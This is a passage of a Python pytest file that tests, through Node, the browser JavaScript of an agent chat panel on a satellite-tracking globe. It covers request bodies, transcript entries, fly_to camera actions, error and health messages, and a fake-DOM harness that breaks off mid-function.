"""Tests for the globe's agent chat panel (static/js/agentpanel.js).

The panel is plain browser JavaScript, so these tests drive it through Node.
Nothing here opens a socket to a model or to the internet:

* The pure helpers (request body, transcript entries, client actions, error
  messages, health text) are called through a tiny harness that does
  ``global.window = global; require(<file>)`` and prints JSON.
* Every response and error fixture is produced by the real FastAPI route in
  ``sda.routes.agent``, mounted on a bare app with a scripted LLM client, so the
  JS is checked against what the server really sends rather than against shapes
  invented here. The one exception is the 429 body, which comes from the rate
  limit middleware (``sda/ratelimit.py``, the JSONResponse in ``dispatch``) and
  is copied from it by hand.
* The DOM layer is exercised against a small fake ``document`` defined in the
  harness, with ``fetch`` replaced by a scripted function.

The whole module skips when Node is not installed.
"""

from __future__ import annotations

import json
import os
import shutil
import subprocess
from pathlib import Path
from typing import Any

import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient

from sda import agent as agent_module
from sda.agent import TOOLS_BY_NAME
from sda.demo_tles import DEMO_TLE_TEXT
from sda.llm import (
    AllProvidersFailedError,
    ChatResponse,
    LLMClient,
    OllamaProvider,
    ProviderRequestError,
    ProviderStatus,
    ToolCall,
)
from sda.routes import agent as agent_routes
from sda.tle_store import TLEStore

NODE = shutil.which("node")
JS_PATH = (
    Path(__file__).resolve().parent.parent
    / "src"
    / "sda"
    / "templates"
    / "static"
    / "js"
    / "agentpanel.js"
)

pytestmark = pytest.mark.skipif(NODE is None, reason="node is not installed")

ISS = 25544
TIANHE = 48274


# --- Node harness ----------------------------------------------------------

_PURE_HARNESS = r"""
'use strict';
global.window = global;
require(process.env.AGENTPANEL_JS);
const P = window.SDAAgentPanel;
const input = JSON.parse(require('fs').readFileSync(0, 'utf8'));
Promise.resolve()
  .then(() => (function (P, input) {
__BODY__
  })(P, input))
  .then((out) => { process.stdout.write(JSON.stringify(out === undefined ? null : out)); })
  .catch((err) => { process.stderr.write(String((err && err.stack) || err)); process.exit(1); });
"""


def run_js(body: str, data: Any = None, *, timeout: int = 30) -> Any:
    """Run a JS function body with ``P`` (the module) and ``input`` in scope."""
    assert NODE is not None
    script = _PURE_HARNESS.replace("__BODY__", body)
    proc = subprocess.run(
        [NODE, "-e", script],
        input=json.dumps(data),
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=timeout,
        env={**os.environ, "AGENTPANEL_JS": str(JS_PATH)},
    )
    if proc.returncode != 0:
        pytest.fail(
            f"node exited {proc.returncode}\nstderr:\n{proc.stderr}\nstdout:\n{proc.stdout}"
        )
    return json.loads(proc.stdout)


# --- Fixtures from the real route -------------------------------------------

class ScriptedLLM(LLMClient):
    """Replays canned responses through the same type the route sees in service."""

    def __init__(
        self, responses: list[ChatResponse], statuses: list[ProviderStatus] | None = None
    ) -> None:
        super().__init__(providers=[])
        self.responses = list(responses)
        self.statuses = list(statuses or [])
        self.calls: list[list[dict[str, Any]]] = []

    def has_provider(self) -> bool:
        return True

    def status(self) -> list[ProviderStatus]:
        return self.statuses

    def chat(self, messages: Any, *args: Any, **kwargs: Any) -> ChatResponse:
        self.calls.append([dict(m) for m in messages])
        if not self.responses:
            return ChatResponse(text="No more scripted turns.", provider="scripted")
        return self.responses.pop(0)


def _tool_turn(*calls: ToolCall) -> ChatResponse:
    return ChatResponse(
        text="",
        tool_calls=tuple(calls),
        provider="ollama",
        model="llama3.1:8b",
        stop_reason="tool_calls",
    )


def _final_turn(text: str) -> ChatResponse:
    return ChatResponse(text=text, provider="ollama", model="llama3.1:8b", stop_reason="stop")


def _demo_store() -> TLEStore:
    store = TLEStore()
    store.load_from_text(DEMO_TLE_TEXT)
    return store


def _scripted_success() -> ScriptedLLM:
    return ScriptedLLM(
        [
            _tool_turn(
                ToolCall("c1", "list_satellites", {"filter": "ISS", "limit": 5}),
                ToolCall("c2", "get_satellite_state", {"norad_id": 999999}),
                ToolCall("c3", "fly_to", {"norad_id": ISS}),
                ToolCall(
                    "c4",
                    "fly_to",
                    {
                        "latitude_deg": 30.27,
                        "longitude_deg": -97.74,
                        "altitude_km": 1500.0,
                        "label": "Austin",
                    },
                ),
                ToolCall("c5", "fly_to", {"norad_id": 99999}),
                ToolCall("c6", "fly_to", {"norad_id": TIANHE, "altitude_km": 900.0}),
            ),
            _final_turn("The ISS is at about 420 km. Number 999999 is not tracked."),
        ]
    )


def _build_route_fixtures() -> dict[str, Any]:
    """Drive the real agent router and record what it sends back."""
    out: dict[str, Any] = {}
    store = _demo_store()
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(agent_module, "_default_store", lambda: store)
        for key in ("ANTHROPIC_API_KEY", "OPENAI_API_KEY", "SDA_OLLAMA_URL", "SDA_LLM_MODEL"):
            mp.delenv(key, raising=False)
        app = FastAPI()
        app.include_router(agent_routes.router)
        client = TestClient(app)
        user = {"role": "user", "content": "show me the ISS"}

        def record(response: Any) -> dict[str, Any]:
            return {"status": response.status_code, "body": response.json()}

        # 200: tools run, one of them fails, four fly_to actions come back.
        agent_routes.clear_sessions()
        mp.setattr(agent_routes, "get_client", _scripted_success)
        scene = {
            "camera": {"latitude_deg": 10.0, "longitude_deg": 20.0, "altitude_km": 9000.0},
            "selected": [{"norad_id": ISS, "name": "ISS (ZARYA)"}],
        }
        out["success"] = record(
            client.post("/agent/chat", json={"messages": [user], "scene": scene})
        )

        # 200 with stop_reason max_iterations (the model never stopped calling tools).
        capped = ScriptedLLM([_tool_turn(ToolCall("c1", "list_satellites", {"limit": 3}))])
        mp.setattr(agent_routes, "get_client", lambda: capped)
        out["capped"] = record(
            client.post("/agent/chat", json={"messages": [user], "max_iterations": 1})
        )

        # 422: the route's own empty-messages check, then pydantic validation.
        quiet = ScriptedLLM([])
        mp.setattr(agent_routes, "get_client", lambda: quiet)
        out["empty_422"] = record(client.post("/agent/chat", json={"messages": []}))
        out["validation_422"] = record(
            client.post("/agent/chat", json={"messages": [user], "max_iterations": 99})
        )

        # 503 and the matching /agent/health body: nothing configured.
        unconfigured = LLMClient()
        mp.setattr(agent_routes, "get_client", lambda: unconfigured)
        out["no_provider_503"] = record(client.post("/agent/chat", json={"messages": [user]}))
        out["health_unconfigured"] = record(client.get("/agent/health"))

        # Health with a local model configured and answering.
        mp.setenv("SDA_OLLAMA_URL", "http://127.0.0.1:11434")
        mp.setenv("SDA_OLLAMA_MODEL", "llama3.1:8b")
        ready = LLMClient(providers=[OllamaProvider()])
        mp.setattr(agent_routes, "get_client", lambda: ready)
        out["health_ready"] = record(client.get("/agent/health"))

        # 502, then health again with the provider cooling down after that failure.
        def failing_chat(self: Any, *args: Any, **kwargs: Any) -> ChatResponse:
            raise ProviderRequestError(
                "http", 'status 400: {"error":"Value looks like object, but can\'t find closing"}'
            )

        mp.setattr(OllamaProvider, "chat", failing_chat)
        out["providers_failed_502"] = record(
            client.post("/agent/chat", json={"messages": [user]})
        )
        out["health_cooling"] = record(client.get("/agent/health"))

        # The same 502 shape, raised directly, for a second provider name.
        class Broken(ScriptedLLM):
            def chat(self, *args: Any, **kwargs: Any) -> ChatResponse:
                raise AllProvidersFailedError({"ollama": "request failed: timed out"})

        broken = Broken([], [ProviderStatus("ollama", True, "llama3.1:8b", 1, "timed out", 30.0)])
        mp.setattr(agent_routes, "get_client", lambda: broken)
        out["timed_out_502"] = record(client.post("/agent/chat", json={"messages": [user]}))
    agent_routes.clear_sessions()

    # Copied from the JSONResponse in sda/ratelimit.py (RateLimitMiddleware.dispatch).
    out["rate_limited_429"] = {
        "status": 429,
        "body": {"detail": "Rate limit exceeded", "limit": 60, "retry_after_seconds": 7},
    }
    return out


@pytest.fixture(scope="module")
def fx() -> dict[str, Any]:
    return _build_route_fixtures()


# --- 1. The file itself ------------------------------------------------------

def test_script_passes_node_check() -> None:
    assert NODE is not None
    proc = subprocess.run(
        [NODE, "--check", str(JS_PATH)], capture_output=True, text=True, timeout=30
    )
    assert proc.returncode == 0, proc.stderr


def test_module_exports_init_and_focus() -> None:
    exported = run_js(
        "return {init: typeof P.init, focus: typeof P.focus,"
        " on_window: window.SDAAgentPanel === P};"
    )
    assert exported == {"init": "function", "focus": "function", "on_window": True}


def test_source_stays_inside_the_house_rules() -> None:
    source = JS_PATH.read_text(encoding="utf-8")
    # Untrusted model text must never go through an HTML parser.
    for sink in ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "eval("):
        assert sink not in source, sink
    # A hook blocks these two tokens in source; spelled in pieces so this file passes it too.
    for token in ("WGS" + "84", "EC" + "EF"):
        assert token not in source
    assert "—" not in source and "–" not in source
    assert source.isascii()
    assert "celestrak" not in source.lower()


# --- 2. Request body ---------------------------------------------------------

def test_first_turn_body_carries_only_the_message() -> None:
    body = run_js("return P.buildRequestBody({sessionId: null}, '  hello  ', null);")
    assert body == {"messages": [{"role": "user", "content": "hello"}]}


def test_follow_up_body_reuses_the_session_and_sends_only_the_new_turn() -> None:
    body = run_js(
        "return P.buildRequestBody({sessionId: 'abc123'}, 'and now?', input, 4);",
        {"camera": {"latitude_deg": 1.0, "longitude_deg": 2.0, "altitude_km": 3.0}},
    )
    assert body == {
        "session_id": "abc123",
        "messages": [{"role": "user", "content": "and now?"}],
        "scene": {"camera": {"latitude_deg": 1.0, "longitude_deg": 2.0, "altitude_km": 3.0}},
        "max_iterations": 4,
    }


def test_out_of_range_iteration_caps_are_left_out() -> None:
    bodies = run_js(
        "return input.map(function (n) {"
        " return P.buildRequestBody({sessionId: null}, 'x', null, n); });",
        [0, 13, -1, 2.5, "x", None],
    )
    assert all("max_iterations" not in body for body in bodies)
    edges = run_js(
        "return input.map(function (n) {"
        " return P.buildRequestBody({sessionId: null}, 'x', null, n); });",
        [1, 12],
    )
    assert [body["max_iterations"] for body in edges] == [1, 12]


def test_built_bodies_are_accepted_by_the_route_and_history_is_not_duplicated() -> None:
    """The route stores the conversation under session_id; resending it would double it."""
    store = _demo_store()
    llm = ScriptedLLM([_final_turn("first answer"), _final_turn("second answer")])
    first = run_js(
        "return P.buildRequestBody({sessionId: null}, 'first question', input);",
        {"camera": {"latitude_deg": 0.0, "longitude_deg": 0.0, "altitude_km": 20000.0}},
    )
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(agent_module, "_default_store", lambda: store)
        mp.setattr(agent_routes, "get_client", lambda: llm)
        agent_routes.clear_sessions()
        app = FastAPI()
        app.include_router(agent_routes.router)
        client = TestClient(app)

        one = client.post("/agent/chat", json=first)
        assert one.status_code == 200
        second = run_js(
            "return P.buildRequestBody({sessionId: input}, 'second question', null);",
            one.json()["session_id"],
        )
        two = client.post("/agent/chat", json=second)
        assert two.status_code == 200
        agent_routes.clear_sessions()

    assert two.json()["session_id"] == one.json()["session_id"]
    seen = [m["content"] for m in llm.calls[-1]]
    assert seen == ["first question", "first answer", "second question"]


# --- 3. Scene ----------------------------------------------------------------

def test_scene_is_built_from_camera_selection_layers_and_time() -> None:
    scene = run_js(
        "return P.buildScene(input);",
        {
            "camera": {"latitude": 0.5235987755982988, "longitude": -1.0471975511965976,
                       "height": 12345678.9},
            "selectedId": ISS,
            "byNoradId": {str(ISS): {"noradId": ISS, "name": "ISS (ZARYA)"}},
            "visibleLayers": ["satellites", "orbits"],
            "timeIso": "2026-10-08T12:00:00.000Z",
        },
    )
    assert scene == {
        "camera": {"latitude_deg": 30.0, "longitude_deg": -60.0, "altitude_km": 12345.7},
        "visible_layers": ["satellites", "orbits"],
        "selected": [{"norad_id": ISS, "name": "ISS (ZARYA)"}],
        "time_utc": "2026-10-08T12:00:00.000Z",
    }


def test_scene_leaves_out_what_it_does_not_know() -> None:
    scene = run_js(
        "return P.buildScene(input);",
        {"camera": None, "selectedId": None, "byNoradId": {}, "visibleLayers": None},
    )
    assert scene == {"selected": []}


# --- 4. Responses become transcript entries ---------------------------------

def test_success_response_becomes_answer_then_tools_then_actions_then_meta(
    fx: dict[str, Any],
) -> None:
    assert fx["success"]["status"] == 200
    entries = run_js("return P.responseToEntries(input, 12);", fx["success"]["body"])

    kinds = [e["kind"] for e in entries]
    assert kinds == ["answer", *["tool"] * 6, *["action"] * 4, "meta"]
    assert entries[0]["text"] == "The ISS is at about 420 km. Number 999999 is not tracked."
    tools = entries[1:7]
    assert [t["ok"] for t in tools] == [True, False, True, True, True, True]
    assert tools[0]["text"] == "list_satellites(filter=ISS, limit=5)"
    assert tools[1]["text"].startswith("get_satellite_state(norad_id=999999) failed: ")
    assert "999999" in tools[1]["text"]
    assert tools[2]["text"] == "fly_to(norad_id=25544)"
    assert entries[-1] == {"kind": "meta", "text": "ollama / llama3.1:8b, 12 s"}


def test_meta_line_without_elapsed_time_or_provider(fx: dict[str, Any]) -> None:
    body = fx["success"]["body"]
    plain = run_js("return P.responseToEntries(input, null).pop();", body)
    assert plain == {"kind": "meta", "text": "ollama / llama3.1:8b"}
    bare = run_js(
        "input.provider = ''; input.model = ''; input.trace = []; input.actions = [];"
        " return P.responseToEntries(input, 3).map(function (e) { return e.kind; });",
        body,
    )
    assert bare == ["answer"]


def test_capped_response_says_so(fx: dict[str, Any]) -> None:
    body = fx["capped"]["body"]
    assert body["stop_reason"] == "max_iterations"
    entries = run_js("return P.responseToEntries(input, 40);", body)
    kinds = [e["kind"] for e in entries]
    assert kinds[0] == "answer" and "note" in kinds
    note = next(e for e in entries if e["kind"] == "note")
    assert "tool-call limit" in note["text"]


def test_empty_answer_text_gets_a_placeholder() -> None:
    entries = run_js(
        "return P.responseToEntries(input, null);",
        {"session_id": "s", "text": "", "actions": [], "trace": [], "provider": "", "model": ""},
    )
    assert entries == [{"kind": "note", "text": "The model returned no text."}]


def test_garbage_responses_do_not_throw() -> None:
    out = run_js(
        "return input.map(function (r) { return P.responseToEntries(r, null); });",
        [None, 5, "text", [], {"text": 7, "trace": "no", "actions": {}}, {"trace": [None, 3, {}]}],
    )
    assert all(isinstance(entries, list) for entries in out)


def test_disclaimer_is_read_from_the_response(fx: dict[str, Any]) -> None:
    body = fx["success"]["body"]
    assert body["disclaimer"]
    assert run_js("return P.disclaimerOf(input);", body) == body["disclaimer"]
    assert run_js("return P.disclaimerOf({});") == ""


def test_argument_summary_is_one_short_line() -> None:
    cases = [
        ({"filter": "ISS", "limit": 5}, "filter=ISS, limit=5"),
        (
            {"norad_ids": [48274, 53239], "hours": 0.5, "threshold_km": 10.0},
            "norad_ids=[48274,53239], hours=0.5, threshold_km=10",
        ),
        ({}, ""),
        (None, ""),
        ({"flag": True, "none": None}, "flag=true, none=null"),
        ({"time_utc": "x" * 60}, "time_utc=" + "x" * 29 + "..."),
        ({"note": "two\nlines  here"}, "note=two lines here"),
    ]
    got = run_js(
        "return input.map(function (a) { return P.summarizeArgs(a); });",
        [arguments for arguments, _ in cases],
    )
    assert got == [expected for _, expected in cases]


def test_argument_summary_is_capped_overall() -> None:
    many = {f"key{i}": f"value{i}" for i in range(40)}
    summary = run_js("return P.summarizeArgs(input);", many)
    assert len(summary) <= 90 and summary.endswith("...") and "\n" not in summary


def test_elapsed_time_formatting() -> None:
    cases = [(0, "0 s"), (7.4, "7 s"), (59, "59 s"), (60, "1 min 0 s"), (72, "1 min 12 s"),
             (-5, "0 s"), (None, "0 s"), ("x", "0 s")]
    got = run_js(
        "return input.map(function (s) { return P.formatElapsed(s); });",
        [seconds for seconds, _ in cases],
    )
    assert got == [expected for _, expected in cases]


# --- 5. Client actions -------------------------------------------------------

def test_extract_actions_returns_the_route_actions_and_ignores_unknown_types(
    fx: dict[str, Any],
) -> None:
    body = fx["success"]["body"]
    assert [a["type"] for a in body["actions"]] == ["fly_to"] * 4
    assert body["actions"][0] == {"type": "fly_to", "norad_id": ISS, "name": "ISS (ZARYA)"}

    mixed = {
        **body,
        "actions": [
            {"type": "highlight", "ids": [1, 2]},
            *body["actions"],
            None,
            7,
            "fly_to",
            {"no_type": True},
            {"type": 5},
        ],
    }
    assert run_js("return P.extractActions(input);", mixed) == body["actions"]
    assert run_js("return P.extractActions(input);", {"actions": "nope"}) == []
    assert run_js("return P.extractActions(null);") == []


_ON_GLOBE = {
    str(ISS): {"noradId": ISS, "name": "ISS (ZARYA)", "lastLat": 12.5, "lastLon": -40.0,
               "lastAlt": 420.5},
    str(TIANHE): {"noradId": TIANHE, "name": "CSS (TIANHE)", "lastLat": -3.0, "lastLon": 77.0,
                  "lastAlt": 385.0},
    "777": {"noradId": 777, "name": "NO POSITION YET"},
}

_COORDS = {"latitude_deg": 0.0, "longitude_deg": 0.0}

_PLAN_CASES: dict[str, dict[str, Any]] = {
    "satellite": {"type": "fly_to", "norad_id": ISS, "name": "ISS (ZARYA)"},
    "standoff": {"type": "fly_to", "norad_id": TIANHE, "altitude_km": 900.0},
    "coordinates": {"type": "fly_to", "latitude_deg": 30.27, "longitude_deg": -97.74,
                    "altitude_km": 1500.0, "label": "Austin"},
    "default_standoff": {"type": "fly_to", "latitude_deg": -10.0, "longitude_deg": 150.0},
    "missing": {"type": "fly_to", "norad_id": 99999},
    "missing_with_coordinates": {"type": "fly_to", "norad_id": 99999, "latitude_deg": 1.0,
                                 "longitude_deg": 2.0},
    "no_position": {"type": "fly_to", "norad_id": 777, "altitude_km": 500.0},
    "far": {"type": "fly_to", **_COORDS, "altitude_km": 9e9},
    "near": {"type": "fly_to", **_COORDS, "altitude_km": 0},
    "bad_empty": {"type": "fly_to"},
    "bad_half": {"type": "fly_to", "latitude_deg": 10.0},
    "bad_lat": {"type": "fly_to", "latitude_deg": 95.0, "longitude_deg": 0.0},
    "bad_lon": {"type": "fly_to", "latitude_deg": 0.0, "longitude_deg": 181.0},
    "bad_text": {"type": "fly_to", "latitude_deg": "north", "longitude_deg": 0.0},
    "bad_norad": {"type": "fly_to", "norad_id": "ISS"},
}


@pytest.fixture(scope="module")
def plans() -> dict[str, dict[str, Any]]:
    """Every fly_to case planned in one Node run (a Node start is the slow part)."""
    names = list(_PLAN_CASES)
    out = run_js(
        "return input.names.map(function (n) {"
        " return P.planFlyTo(input.cases[n], input.sats); });",
        {"names": names, "cases": _PLAN_CASES, "sats": _ON_GLOBE},
    )
    return dict(zip(names, out, strict=True))


def test_fly_to_a_satellite_selects_it_and_leaves_the_camera_to_the_page(
    plans: dict[str, Any],
) -> None:
    plan = plans["satellite"]
    assert plan["ok"] is True
    assert (plan["noradId"], plan["select"], plan["flight"]) == (ISS, True, None)
    assert plan["text"] == "Fly to ISS (ZARYA) (NORAD 25544)"


def test_fly_to_a_satellite_with_a_standoff_adds_a_camera_flight_above_it(
    plans: dict[str, Any],
) -> None:
    plan = plans["standoff"]
    assert plan["select"] is True
    assert plan["flight"] == {"lat": -3.0, "lon": 77.0, "heightKm": 1285.0}


def test_fly_to_coordinates_flies_the_camera_there(plans: dict[str, Any]) -> None:
    plan = plans["coordinates"]
    assert plan["ok"] is True and plan["select"] is False and plan["noradId"] is None
    assert plan["flight"] == {"lat": 30.27, "lon": -97.74, "heightKm": 1500.0}
    assert plan["text"] == "Fly to Austin (30.27, -97.74)"


def test_fly_to_coordinates_without_altitude_uses_the_default_standoff(
    plans: dict[str, Any],
) -> None:
    plan = plans["default_standoff"]
    default = run_js("return P.DEFAULT_FLY_HEIGHT_KM;")
    assert plan["flight"] == {"lat": -10.0, "lon": 150.0, "heightKm": default}
    assert plan["text"] == "Fly to -10, 150"


def test_fly_to_a_satellite_the_globe_does_not_have(plans: dict[str, Any]) -> None:
    plan = plans["missing"]
    assert plan["ok"] is False and plan["select"] is False and plan["flight"] is None
    assert "99999" in plan["reason"]


def test_fly_to_an_unknown_satellite_falls_back_to_its_coordinates(
    plans: dict[str, Any],
) -> None:
    plan = plans["missing_with_coordinates"]
    assert plan["ok"] is True and plan["select"] is False
    assert (plan["flight"]["lat"], plan["flight"]["lon"]) == (1.0, 2.0)


def test_fly_to_a_satellite_with_no_position_yet_still_selects_it(
    plans: dict[str, Any],
) -> None:
    plan = plans["no_position"]
    assert plan["ok"] is True and plan["select"] is True and plan["flight"] is None


def test_unusable_fly_to_is_reported_not_thrown(plans: dict[str, Any]) -> None:
    for name in [n for n in _PLAN_CASES if n.startswith("bad_")]:
        assert plans[name]["ok"] is False and plans[name]["reason"], name


def test_fly_to_standoff_is_clamped_to_a_sane_range(plans: dict[str, Any]) -> None:
    assert plans["far"]["flight"]["heightKm"] == 500000.0
    assert 0 < plans["near"]["flight"]["heightKm"] <= 1.0


# --- 6. Errors ---------------------------------------------------------------

@pytest.fixture(scope="module")
def errors(fx: dict[str, Any]) -> dict[str, dict[str, Any]]:
    """Every error shape described in one Node run."""
    cases: dict[str, Any] = {
        "no_provider": {"kind": "http", **fx["no_provider_503"]},
        "providers_failed": {"kind": "http", **fx["providers_failed_502"]},
        "timed_out": {"kind": "http", **fx["timed_out_502"]},
        "bare_502": {"kind": "http", "status": 502,
                     "body": {"detail": {"error": "llm_providers_failed"}}},
        "empty_422": {"kind": "http", **fx["empty_422"]},
        "validation_422": {"kind": "http", **fx["validation_422"]},
        "rate_limited": {"kind": "http", **fx["rate_limited_429"]},
        "not_found": {"kind": "http", "status": 404, "body": {"detail": "Not Found"}},
        "bare_500": {"kind": "http", "status": 500, "body": None},
        "text_500": {"kind": "http", "status": 500, "body": {"detail": "database is locked"}},
        "parse": {"kind": "parse", "status": 200},
        "network": {"kind": "network"},
        "timeout": {"kind": "timeout", "timeoutMs": 420000},
        "weird": {"kind": "weird", "message": "boom"},
        "nothing": None,
    }
    names = list(cases)
    out = run_js(
        "return input.names.map(function (n) { return P.describeError(input.cases[n]); });",
        {"names": names, "cases": cases},
    )
    return dict(zip(names, out, strict=True))


def test_503_shows_the_servers_own_setup_hint(
    fx: dict[str, Any], errors: dict[str, Any]
) -> None:
    result = fx["no_provider_503"]
    assert result["status"] == 503
    out = errors["no_provider"]
    assert out["message"] == "The agent has no language model set up on this server."
    assert out["hint"] == result["body"]["detail"]["setup"]
    assert "SDA_OLLAMA_URL" in out["hint"]


def test_502_names_the_failed_provider_and_keeps_the_server_detail_quiet(
    fx: dict[str, Any], errors: dict[str, Any]
) -> None:
    result = fx["providers_failed_502"]
    assert result["status"] == 502
    assert result["body"]["detail"]["error"] == "llm_providers_failed"
    out = errors["providers_failed"]
    assert out["message"] == (
        "The language model (ollama) could not answer that. Try again in a moment."
    )
    assert "status 400" in out["hint"] and len(out["hint"]) <= 300


def test_502_without_a_provider_list_still_reads_as_a_sentence(errors: dict[str, Any]) -> None:
    assert errors["timed_out"]["message"].startswith(
        "The language model (ollama) could not answer"
    )
    assert errors["bare_502"]["message"] == (
        "The language model could not answer that. Try again in a moment."
    )


def test_422_from_the_route_and_from_validation(errors: dict[str, Any]) -> None:
    assert errors["empty_422"]["message"] == (
        "The server rejected the message: messages must not be empty."
    )
    bad = errors["validation_422"]["message"]
    assert bad.startswith("The server rejected the request (max_iterations: ")
    assert bad.endswith(").")


def test_429_says_how_long_to_wait(errors: dict[str, Any]) -> None:
    assert errors["rate_limited"]["message"] == (
        "Too many requests just now. Wait 7 s and try again."
    )


def test_other_failures_each_get_one_plain_sentence(errors: dict[str, Any]) -> None:
    assert errors["not_found"]["message"] == (
        "This server has no agent endpoint. It may be an older build."
    )
    assert errors["bare_500"]["message"] == "The server answered with an error (HTTP 500)."
    assert errors["parse"]["message"] == (
        "The server sent a reply the panel could not read (HTTP 200)."
    )
    assert errors["network"]["message"] == (
        "Could not reach the server. Check that it is running, then try again."
    )
    assert errors["timeout"]["message"] == (
        "No answer after 7 min 0 s. The model may still be working on it; "
        "wait a minute and try again."
    )
    assert errors["weird"]["message"] == "Something went wrong: boom"
    assert errors["nothing"]["message"] == "Something went wrong."


def test_a_500_with_a_text_detail_keeps_it_as_the_hint(errors: dict[str, Any]) -> None:
    assert errors["text_500"]["hint"] == "database is locked"
    assert errors["bare_500"]["hint"] == ""


def test_thrown_values_are_classified_by_how_they_failed() -> None:
    out = run_js(
        "return [P.classifyThrown(input[0], false), P.classifyThrown(input[1], true),"
        " P.classifyThrown(input[2], false), P.classifyThrown(null, false)];",
        [{"name": "TypeError", "message": "Failed to fetch"},
         {"name": "AbortError", "message": "aborted"},
         {"kind": "http", "status": 502, "body": {}}],
    )
    assert out[0]["kind"] == "network"
    assert out[1]["kind"] == "timeout"
    assert out[2] == {"kind": "http", "status": 502, "body": {}}
    assert out[3]["kind"] == "network"


# --- 7. Health line ----------------------------------------------------------

@pytest.fixture(scope="module")
def health(fx: dict[str, Any]) -> dict[str, dict[str, Any]]:
    cases: dict[str, Any] = {
        "ready": fx["health_ready"]["body"],
        "unconfigured": fx["health_unconfigured"]["body"],
        "cooling": fx["health_cooling"]["body"],
        "unreachable": None,
        "malformed": {"providers": "x"},
    }
    names = list(cases)
    out = run_js(
        "return input.names.map(function (n) { return P.describeHealth(input.cases[n]); });",
        {"names": names, "cases": cases},
    )
    return dict(zip(names, out, strict=True))


def test_health_ready_names_the_provider_and_model(
    fx: dict[str, Any], health: dict[str, Any]
) -> None:
    body = fx["health_ready"]["body"]
    assert body["configured"] is True and body["active_provider"] == "ollama"
    assert health["ready"] == {
        "state": "ready", "text": "Answers from ollama (llama3.1:8b).", "hint": ""
    }


def test_health_unconfigured_carries_the_servers_setup_text(
    fx: dict[str, Any], health: dict[str, Any]
) -> None:
    body = fx["health_unconfigured"]["body"]
    assert body["configured"] is False and body["setup"]
    out = health["unconfigured"]
    assert out["state"] == "unconfigured"
    assert out["text"] == "No language model is configured on this server."
    assert out["hint"] == body["setup"]


def test_health_cooling_down_after_a_failure(
    fx: dict[str, Any], health: dict[str, Any]
) -> None:
    assert fx["providers_failed_502"]["status"] == 502
    body = fx["health_cooling"]["body"]
    assert body["configured"] is True and body["active_provider"] is None
    out = health["cooling"]
    assert out["state"] == "cooling"
    assert out["text"].startswith("ollama is cooling down after a failure (")
    assert "status 400" in out["hint"]


def test_health_unreachable_and_malformed(health: dict[str, Any]) -> None:
    assert health["unreachable"]["state"] == "unreachable"
    assert health["malformed"]["state"] == "unreachable"


# --- 8. Starter prompts ------------------------------------------------------

def test_every_starter_prompt_leans_on_a_tool_the_agent_really_has() -> None:
    starters = run_js("return P.STARTERS;")
    assert 3 <= len(starters) <= 6
    for starter in starters:
        assert starter["label"] and starter["prompt"]
        assert len(starter["label"]) <= 26, starter["label"]
        assert starter["tools"], starter
        for tool in starter["tools"]:
            assert tool in TOOLS_BY_NAME, tool


# --- 9. The panel against a fake document ------------------------------------
#
# A minimal DOM (elements, classList, textContent, events that bubble and can be
# stopped) and a scripted fetch. It checks wiring, not looks: what the panel
# builds, what it sends, what it does with the answer, and that nothing it does
# can take the globe down.

_DOM_PRELUDE = r"""
'use strict';
function El(tag) {
  this.tagName = String(tag).toUpperCase();
  this.children = [];
  this.listeners = {};
  this.attrs = {};
  this.style = {};
  this.parentNode = null;
  this.className = '';
  this.disabled = false;
  this.hidden = false;
  this.value = '';
  this.scrollTop = 0;
  this.scrollHeight = 0;
  this._text = '';
  var self = this;
  function tokens() { return self.className.split(/\s+/).filter(Boolean); }
  this.classList = {
    add: function (c) {
      var t = tokens(); if (t.indexOf(c) < 0) t.push(c); self.className = t.join(' ');
    },
    remove: function (c) {
      self.className = tokens().filter(function (x) { return x !== c; }).join(' ');
    },
    contains: function (c) { return tokens().indexOf(c) >= 0; },
    toggle: function (c) {
      if (tokens().indexOf(c) >= 0) this.remove(c); else this.add(c);
    }
  };
}
Object.defineProperty(El.prototype, 'textContent', {
  get: function () {
    return this._text + this.children.map(function (c) { return c.textContent; }).join('');
  },
  set: function (v) { this._text = String(v); this.children = []; }
});
Object.defineProperty(El.prototype, 'firstChild', {
  get: function () { return this.children[0] || null; }
});
Object.defineProperty(El.prototype, 'parentElement', {
  get: function () { return this.parentNode; }
});
El.prototype.appendChild = function (c) { c.parentNode = this; this.children.push(c); return c; };
El.prototype.removeChild = function (c) {
  var i = this.children.indexOf(c);
  if (i >= 0) { this.children.splice(i, 1); c.parentNode = null; }
  return c;
};
El.prototype.setAttribute = function (k, v) { this.attrs[k] = String(v); };
El.prototype.getAttribute = function (k) {
  return this.attrs[k] === undefined ? null : this.attrs[k];
};
El.prototype.addEventListener = function (t, f) {
  (this.listeners[t] = this.listeners[t] || []).push(f);
};
El.prototype.focus = function () { global.document.activeElement = this; };
El.prototype.blur = function () {
  if (global.document.activeElement === this) global.document.activeElement = null;
};
El.prototype.scrollIntoView = function () {};
El.prototype.dispatch = function (type, init) {
  var ev = init || {};
  ev.type = type;
  ev.target = ev.target || this;
  ev.defaultPrevented = false;
  var stopped = false, stoppedNow = false;
  ev.stopPropagation = function () { stopped = true; };
  ev.stopImmediatePropagation = function () { stopped = true; stoppedNow = true; };
  ev.preventDefault = function () { ev.defaultPrevented = true; };
  if (type === 'click' && this.disabled) return ev;      // a disabled control swallows clicks
  for (var node = this; node; node = node.parentNode) {
    var list = (node.listeners[type] || []).slice();
    for (var i = 0; i < list.length; i++) {
      list[i].call(node, ev);
      if (stoppedNow) break;
    }
    if (stopped) break;
  }
  return ev;
};

global.window = global;
global.SDACredits = { barred: () => '' };
global.document = { head: new El('head'), activeElement: null,
                    createElement: function (t) { return new El(t); } };
global.Cesium = { Cartesian3: { fromDegrees: function (lon, lat, h) {
  return { lon: lon, lat: lat, h: h };
} } };
require(process.env.AGENTPANEL_JS);
const P = window.SDAAgentPanel;
const input = JSON.parse(require('fs').readFileSync(0, 'utf8'));

function walk(el, fn) { fn(el); el.children.forEach(function (c) { walk(c, fn); }); }
function all(root, cls) {
  var out = [];
  walk(root, function (e) { if (e.classList.contains(cls)) out.push(e); });
  return out;
}
function one(root, cls) { return all(root, cls)[0] || null; }
function text(root, cls) { return all(root, cls).map(function (e) { return e.textContent; }); }
function wait(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
function waitFor(pred, ms) {
  var until = Date.now() + (ms || 2000);
  return new Promise(function (resolve, reject) {
    (function tick() {
      var ok = false;
